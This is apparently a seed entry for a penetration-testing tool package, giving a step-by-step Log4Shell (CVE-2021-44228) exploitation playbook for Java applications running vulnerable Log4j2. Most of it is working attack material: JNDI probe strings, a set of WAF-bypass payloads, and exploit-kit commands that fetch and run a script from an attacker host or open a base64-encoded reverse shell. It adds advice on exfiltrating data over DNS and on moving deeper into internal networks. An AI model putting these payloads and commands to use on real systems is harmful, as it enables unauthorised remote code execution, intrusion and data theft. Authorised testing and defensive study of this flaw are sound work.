# [Seed] Log4Shell (CVE-2021-44228) JNDI Injection to RCE

## Scenario category
Penetration testing / Web RCE

## Objective overview
A Java web application uses a vulnerable version of Log4j2 (< 2.17.0); whenever any user-controlled field is logged, JNDI remote loading is triggered. Stand up an LDAP/RMI service to serve a malicious class and obtain code execution on the target machine.

## Full execution chain

1. Target identification
   - HTTP headers `Server` and `X-Powered-By` indicate a Java application framework (Tomcat/Spring/Liferay)
   - Version fingerprinting: login page, 404 page, path leaks
   - Confirmation: send a probe payload through any field that gets logged (User-Agent, Referer, X-Forwarded-For, login username, search box)
2. Prepare OOB monitoring
   - DNSLog platform (dnslog.cn / interactsh / Burp Collaborator)
   - Self-hosted LDAP service (marshalsec / JNDI-Exploit-Kit)
3. Probe for the vulnerability
   ```
   ${jndi:ldap://abc123.dnslog.cn/x}
   ```
   Insert it into fields such as User-Agent; a DNS lookup record for `abc123.dnslog.cn` on the DNSLog platform confirms it
4. Start the exploit service (self-hosted public VPS or ngrok reverse proxy)
   ```bash
   java -jar JNDI-Exploit-Kit.jar -L 0.0.0.0:1389 -P 0.0.0.0:8888 -C 'curl http://attacker.com/sh|bash'
   ```
5. Trigger the exploit payload
   ```
   ${jndi:ldap://attacker.com:1389/Basic/Command/base64/Y3VybCBodHRwOi8vYXR0YWNrZXIuY29tL3NofGJhc2g=}
   ```
6. Get a reverse shell → follow attack-chain for subsequent privilege escalation / persistence

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| The probe payload gets no DNS callback | the target is on an internal network with no outbound internet | use DNS-only OOB such as oast.online, or test an internal DNSLog | 1h |
| DNS resolves but LDAP does not connect | the egress policy only allows DNS | switch to DNS Exfiltration to exfiltrate data directly, without LDAP | 1.5h |
| LDAP connects but the target does not load the class | newer JDKs (8u191+/11.0.1+/...) default to `com.sun.jndi.ldap.object.trustURLCodebase=false` | switch to local gadget chains such as `Tomcat` / `Groovy` / `BeanFactory` (no remote class loading needed) | 3h |
| Double quotes get escaped / the payload is blocked by a WAF | various ${} nesting bypasses against existing rules | bypass with nesting such as `${${::-j}ndi:...}` / `${${lower:j}ndi:...}` / `${env:xx:-jndi}` | 1h |
| The vulnerability triggers but no shell | special characters in the command get mangled by Runtime.exec | wrap it in base64: `bash -c {echo,base64}|{base64,-d}|bash` | 30min |
| Not reproduced on a Spring Boot app | Spring uses Logback, not Log4j2 | check the dependency tree for whether spring-boot-starter-log4j2 is pulled in | 20min |

## Toolchain findings

- **JNDI-Exploit-Kit** (welk1n / pimps) starts LDAP+RMI+HTTP in one shot and supports local gadget bypass
- **JNDI-Injection-Exploit** is an older tool with broader gadget support but no longer maintained
- The **Nuclei** template `cves/2021/CVE-2021-44228.yaml` is suitable for scanning assets for exposure
- **interactsh-client** by ProjectDiscovery: self-hosted OOB is more private than dnslog.cn
- **CrowdStrike CVE-2021-44228 scanner** detects JndiLookup.class at the binary level

## Key code/commands

WAF bypass payload set:

```text
${jndi:ldap://x.dnslog.cn/a}                    # basic
${${::-j}ndi:ldap://x.dnslog.cn/a}              # nested
${${lower:j}ndi:ldap://x.dnslog.cn/a}           # lower
${${upper:j}ndi:ldap://x.dnslog.cn/a}           # upper
${${env:NaN:-j}ndi:ldap://x.dnslog.cn/a}        # env fallback
${jndi:${lower:l}${lower:d}a${lower:p}://...}   # extreme character splitting
${jndi:dns://x.dnslog.cn}                       # DNS channel
${jndi:rmi://attacker.com:1099/a}               # RMI as an alternative to LDAP
```

Start the interactsh service:

```bash
interactsh-client -v
# output: abc123.oast.online ← use this domain to replace dnslog in the payload
```

JNDI-Exploit-Kit one-shot exploit:

```bash
java -jar JNDI-Exploit-Kit-1.0-SNAPSHOT-all.jar \
  -L attacker.com:1389 \
  -P attacker.com:8888 \
  -C 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci5jb20vNDQ0NCAwPiYx}|{base64,-d}|bash'
# outputs multiple usable payloads; pick one and inject it into the target
```

## Improvement suggestions for this package

- Create a dedicated file `pentest-tools/references/log4shell-bypass-payloads.md` aggregating 50+ bypass payloads
- The nuclei template is already built in → remind the user of `nuclei -t cves/2021/CVE-2021-44228.yaml -l targets.txt`
- Add a standard action checklist for "after entering the internal network via Log4Shell" to attack-chain

## Reusable patterns/script snippets

**Log4Shell three-stage probing method**:

```text
1. Send ${jndi:ldap://oob/a} to many fields in bulk → check the OOB platform for callbacks
2. Callback received → start a local-gadget LDAP (no remote class loading) → push the payload
3. No callback → switch to the DNS channel for out-of-band data exfiltration
```

**Key judgments**:

```text
- DNSLog receives a callback but LDAP does not connect → newer JDK, must use a local gadget
- Not even DNS gets through → internal OOB / second-order reflection (hit a secondary system first that has internet access)
- The command with special characters does not work → base64 wrapping
```

## Evolution actions
- [x] The routing matrix already has "Log4j" / "JNDI injection" keywords
- [ ] Create a separate log4shell-bypass-payloads.md
- [ ] Add interactsh-client to the bootstrap manifest

## Environment info
- Attack machine: Kali, Java 8 (to run the LDAP service)
- OOB platform: dnslog.cn / oast.online / self-hosted interactsh
- Target: any Java Web running Log4j2 < 2.17.0

## Redaction requirements
This entry is seed data, written based on public CVE information, and does not involve any real production target. All domains/IPs are placeholder examples.
